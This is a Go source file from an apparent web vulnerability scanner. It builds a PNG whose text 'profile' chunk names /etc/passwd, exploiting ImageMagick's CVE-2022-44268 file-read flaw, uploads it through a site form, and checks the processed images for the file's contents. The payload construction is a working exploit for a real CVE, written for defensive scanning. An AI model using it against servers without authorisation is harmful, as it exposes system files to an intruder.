package web

import (
	"bytes"
	"compress/zlib"
	"context"
	"encoding/binary"
	"encoding/hex"
	"hash/crc32"
	"image"
	"image/png"
	"io"
	"net/http"
	"path"
	"strings"

	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

const ruleUploadFileRead = "http.upload.image-file-read"

// rootHex is "root:x:0:0:" written as hex, as ImageMagick writes a
// profile's bytes into a PNG's text.
var rootHex = []byte(hex.EncodeToString([]byte("root:x:0:0:")))

// pngWithProfile is a 1x1 PNG whose tEXt chunk "profile" names file:
// ImageMagick through 7.1.0-51 (7.1.1-0 is fixed; disclosed in February
// 2023) reads the file named there as the image's profile and writes its
// bytes, as hex, into the PNG it makes (CVE-2022-44268).
func pngWithProfile(file string) []byte {
	var img bytes.Buffer
	_ = png.Encode(&img, image.NewGray(image.Rect(0, 0, 1, 1)))
	b := img.Bytes()
	data := append([]byte("profile\x00"), file...)
	chunk := binary.BigEndian.AppendUint32(nil, uint32(len(data))) //nolint:gosec // a short chunk
	typed := append([]byte("tEXt"), data...)
	chunk = append(chunk, typed...)
	chunk = binary.BigEndian.AppendUint32(chunk, crc32.ChecksumIEEE(typed))
	iend := len(b) - 12 // the IEND chunk, last
	return append(append(append([]byte{}, b[:iend]...), chunk...), b[iend:]...)
}

// pngText returns a PNG's text chunks (tEXt, zTXt inflated, iTXt),
// concatenated; nil when it isn't a PNG.
func pngText(b []byte) []byte {
	if !bytes.HasPrefix(b, []byte("\x89PNG\r\n\x1a\n")) {
		return nil
	}
	var out []byte
	for i := 8; i+12 <= len(b); {
		n := int(binary.BigEndian.Uint32(b[i:]))
		if n < 0 || i+12+n > len(b) {
			break
		}
		typ, data := string(b[i+4:i+8]), b[i+8:i+8+n]
		switch typ {
		case "tEXt", "iTXt":
			out = append(out, data...)
		case "zTXt":
			if k := bytes.IndexByte(data, 0); k >= 0 && k+2 <= len(data) {
				if zr, err := zlib.NewReader(bytes.NewReader(data[k+2:])); err == nil {
					inflated, _ := io.ReadAll(io.LimitReader(zr, 1<<20))
					out = append(out, inflated...)
				}
			}
		}
		i += 12 + n
	}
	return out
}

// imageFileRead uploads a PNG whose "profile" text chunk names
// /etc/passwd and looks in the images the answer links (the processed
// copy, under a new name) for the file's bytes: an image processor that
// reads what the image names (ImageMagick's CVE-2022-44268) returns any
// file of the server's that way.
func (u *uploader) imageFileRead(ctx context.Context, stem string) *finding.Finding {
	up := upload{name: stem + "-profile.png", ctype: "image/png", content: pngWithProfile("/etc/passwd")}
	ex, after, before := u.send(ctx, up)
	if ex == nil || ex.Response.StatusCode >= 400 {
		return nil
	}
	seen := map[string]bool{}
	n := 0
	for _, page := range []*httpx.Exchange{ex, after} {
		if page == nil {
			continue
		}
		for _, l := range linksIn(page) {
			p := strings.ToLower(l.Path)
			ext := path.Ext(p)
			if before[l.String()] || seen[l.String()] || !strings.EqualFold(l.Host, u.form.action.Host) ||
				ext != ".png" && ext != ".jpg" && ext != ".jpeg" && ext != ".gif" && ext != ".webp" {
				continue
			}
			seen[l.String()] = true
			if n++; n > 5 || ctx.Err() != nil {
				return nil
			}
			got, err := u.env.HTTP.Get(ctx, l.String())
			if err != nil || got.Response.StatusCode != http.StatusOK {
				continue
			}
			text := bytes.Join(bytes.Fields(pngText(got.Body)), nil)
			if !bytes.Contains(text, rootHex) {
				continue
			}
			u.stored = append(u.stored, l.String())
			ev := got.Evidence()
			ev.Payload = up.name + ": a PNG whose tEXt profile chunk names /etc/passwd"
			ev.Highlight = ""
			ev.Data = map[string]string{"image": l.String(), "form": u.form.page.String(), "found": "root:x:0:0: (as hex)",
				"how": "the processed image the site made from the upload held /etc/passwd's bytes, as hex, in its text: " +
					"the image processor read the file the upload's profile chunk named"}
			ev.Related = []finding.Exchange{ex.Exchange("The upload")}
			return &finding.Finding{RuleID: ruleUploadFileRead, Confidence: finding.ConfidenceCertain, Location: u.location(), Evidence: ev}
		}
	}
	return nil
}
